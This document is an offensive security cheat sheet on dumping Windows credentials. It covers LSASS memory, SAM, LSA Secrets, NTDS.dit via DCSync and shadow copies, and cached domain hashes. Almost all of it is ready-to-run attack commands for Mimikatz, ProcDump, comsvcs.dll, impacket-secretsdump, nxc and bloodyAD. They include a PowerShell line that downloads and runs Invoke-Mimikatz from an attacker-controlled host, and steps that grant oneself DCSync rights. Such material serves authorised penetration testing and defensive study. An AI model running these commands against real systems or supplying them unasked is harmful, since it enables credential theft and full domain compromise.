# Windows Credential Dumping

## LSASS Dumping

LSASS (Local Security Authority Subsystem Service) stores credentials in memory (plaintext passwords, NTLM hashes, Kerberos tickets).

**Requirement**: Local Admin / `SYSTEM` / `SeDebugPrivilege`

### Mimikatz (Windows)

```cmd
.\mimikatz.exe "privilege::debug" "sekurlsa::logonpasswords" "exit"
.\mimikatz.exe "sekurlsa::minidump lsass.dmp" "sekurlsa::logonpasswords" "exit"
```

In-memory via PowerShell:

```powershell
IEX (New-Object Net.WebClient).DownloadString('http://<ATTACKER_IP>/Invoke-Mimikatz.ps1')
Invoke-Mimikatz -DumpCreds
```

### Task Manager (Windows GUI)

```text
Task Manager → Details tab → Right-click lsass.exe → Create dump file
# Saved to: C:\Users\<USERNAME>\AppData\Local\Temp\lsass.DMP
```

### ProcDump (Windows)

Standard dump:

```cmd
procdump.exe -accepteula -ma lsass.exe lsass.dmp
```

Clone method (PssCaptureSnapshot, avoids reading lsass directly):

```cmd
procdump.exe -accepteula -r -ma lsass.exe lsass.dmp
```

### `comsvcs.dll` via `rundll32` (Windows LOLBin)

```cmd
tasklist | findstr lsass
rundll32.exe C:\Windows\System32\comsvcs.dll, MiniDump <LSASS_PID> C:\temp\lsass.dmp full
```

### Cisco Jabber `processdump.exe` (Windows LOLBin)

```powershell
cd "C:\Program Files (x86)\Cisco Systems\Cisco Jabber\x64\"
.\processdump.exe (ps lsass).id C:\temp\lsass.dmp
```

### `lsassy` (Linux — Remote)

```bash
lsassy -d '<DOMAIN>' -u '<USERNAME>' -p '<PASSWORD>' <TARGET_IP>
lsassy -d '<DOMAIN>' -u '<USERNAME>' -H '<NT_HASH>' <TARGET_IP>
nxc smb <TARGET_IP> -u '<USERNAME>' -p '<PASSWORD>' -M lsassy
```

### `pypykatz` (Linux — Offline Parse)

```bash
pypykatz lsa minidump lsass.dmp
pypykatz registry --sam SAM --system SYSTEM --security SECURITY
```

---

## SAM Dumping

SAM (Security Account Manager) stores local user NTLM hashes (local accounts only, not domain hashes).

**Requirement**: Local Admin / `SYSTEM` / `SeBackupPrivilege`

### `reg save` & `esentutl.exe` (Windows)

```cmd
reg save HKLM\SAM C:\temp\SAM
reg save HKLM\SYSTEM C:\temp\SYSTEM
reg save HKLM\SECURITY C:\temp\SECURITY

esentutl.exe /y /vss C:\Windows\System32\config\SAM /d C:\temp\sam
esentutl.exe /y /vss C:\Windows\System32\config\SYSTEM /d C:\temp\system
```

### Parse Offline (Linux)

```bash
impacket-secretsdump -sam SAM -system SYSTEM LOCAL
samdump2 SYSTEM SAM
pypykatz registry --sam SAM --system SYSTEM
```

### Remote & Mimikatz

```bash
nxc smb <TARGET_IP> -u '<USERNAME>' -p '<PASSWORD>' --sam
nxc smb <TARGET_IP> -u '<USERNAME>' -H '<NT_HASH>' --sam
impacket-secretsdump '<DOMAIN>/<USERNAME>:<PASSWORD>@<TARGET_IP>'
```

```cmd
.\mimikatz.exe "privilege::debug" "token::elevate" "lsadump::sam" "exit"
```

---

## LSA Secrets Dumping

LSA Secrets store service account passwords, cached credentials, DPAPI keys, auto-logon passwords, and VPN credentials (`HKLM\SECURITY\Policy\Secrets`).

**Requirement**: `SYSTEM`

```cmd
.\mimikatz.exe "privilege::debug" "token::elevate" "lsadump::secrets" "exit"

reg save HKLM\SYSTEM C:\temp\system
reg save HKLM\SECURITY C:\temp\security
.\mimikatz.exe "lsadump::secrets /system:C:\temp\system /security:C:\temp\security" "exit"
```

```bash
impacket-secretsdump '<DOMAIN>/<USERNAME>:<PASSWORD>@<TARGET_IP>'
impacket-secretsdump -hashes ':<NT_HASH>' '<DOMAIN>/<USERNAME>@<TARGET_IP>'
impacket-secretsdump -sam SAM -security SECURITY -system SYSTEM LOCAL
nxc smb <TARGET_IP> -u '<USERNAME>' -p '<PASSWORD>' --lsa
```

---

## `NTDS.dit` Dumping

`NTDS.dit` is the Active Directory database on Domain Controllers containing all domain user hashes.

**Requirement**: Domain Admin / DCSync rights / `SeBackupPrivilege` on DC

### DCSync (Linux & Windows)

```bash
impacket-secretsdump '<DOMAIN>/<USERNAME>:<PASSWORD>@<DC_IP>' -just-dc
impacket-secretsdump '<DOMAIN>/<USERNAME>:<PASSWORD>@<DC_IP>' -just-dc-ntlm
impacket-secretsdump '<DOMAIN>/<USERNAME>:<PASSWORD>@<DC_IP>' -just-dc-user krbtgt
nxc smb <DC_IP> -u '<USERNAME>' -p '<PASSWORD>' --ntds
```

```cmd
.\mimikatz.exe "lsadump::dcsync /domain:<DOMAIN> /all /csv" "exit"
.\mimikatz.exe "lsadump::dcsync /domain:<DOMAIN> /user:krbtgt" "exit"
```

Add DCSync rights if you have `WriteDACL` on the domain:

```powershell
Add-DomainObjectAcl -TargetIdentity "DC=<DOMAIN>,DC=<TLD>" -PrincipalIdentity '<USERNAME>' -Rights DCSync
```

```bash
bloodyAD --host <DC_IP> -d '<DOMAIN>' -u '<USERNAME>' -p '<PASSWORD>' add dcsync '<USERNAME>'
```

### `ntdsutil` (On DC)

```cmd
ntdsutil.exe "ac i ntds" "ifm" "create full C:\temp" q q
```

```bash
impacket-secretsdump -system SYSTEM -security SECURITY -ntds ntds.dit LOCAL
```

### Volume Shadow Copy (`vssadmin` / `diskshadow` + `robocopy` / `WMI`)

See [WMI Attacks](wmi-attacks.md#4-win32_shadowcopy-ntdsdit--cor_profiler-registry-hijack) for `Win32_ShadowCopy` local and remote `NTDS.dit` extraction via PowerShell.

```cmd
vssadmin create shadow /for=C:
copy \\?\GLOBALROOT\Device\HarddiskVolumeShadowCopy1\Windows\NTDS\ntds.dit C:\temp\ntds.dit
copy \\?\GLOBALROOT\Device\HarddiskVolumeShadowCopy1\Windows\System32\config\SYSTEM C:\temp\system.hive
```

With `SeBackupPrivilege` (`diskshadow` + `robocopy /b`):

```cmd
echo set context persistent nowriters > C:\temp\shadow.txt
echo add volume c: alias gzzcoo >> C:\temp\shadow.txt
echo create >> C:\temp\shadow.txt
echo expose %gzzcoo% g: >> C:\temp\shadow.txt

diskshadow.exe /s C:\temp\shadow.txt
robocopy /b g:\Windows\NTDS\ C:\temp\ ntds.dit
reg save HKLM\SYSTEM C:\temp\SYSTEM
```

```bash
impacket-secretsdump -system SYSTEM -ntds ntds.dit LOCAL
```

---

## Cached Domain Credentials (`DCC2` / `mscash2`)

Stored in `HKLM\SECURITY\Cache`. Cannot be used for Pass-the-Hash — must be cracked offline.

```cmd
.\mimikatz.exe "privilege::debug" "token::elevate" "lsadump::cache" "exit"
```

```bash
impacket-secretsdump '<DOMAIN>/<USERNAME>:<PASSWORD>@<TARGET_IP>'
nxc smb <TARGET_IP> -u '<USERNAME>' -p '<PASSWORD>' --lsa
```

Crack with Hashcat (mode `2100`, format `$DCC2$10240#username#hash`, slow/GPU recommended):

```bash
hashcat -m 2100 '<DCC2_HASH>' <WORDLIST>
```
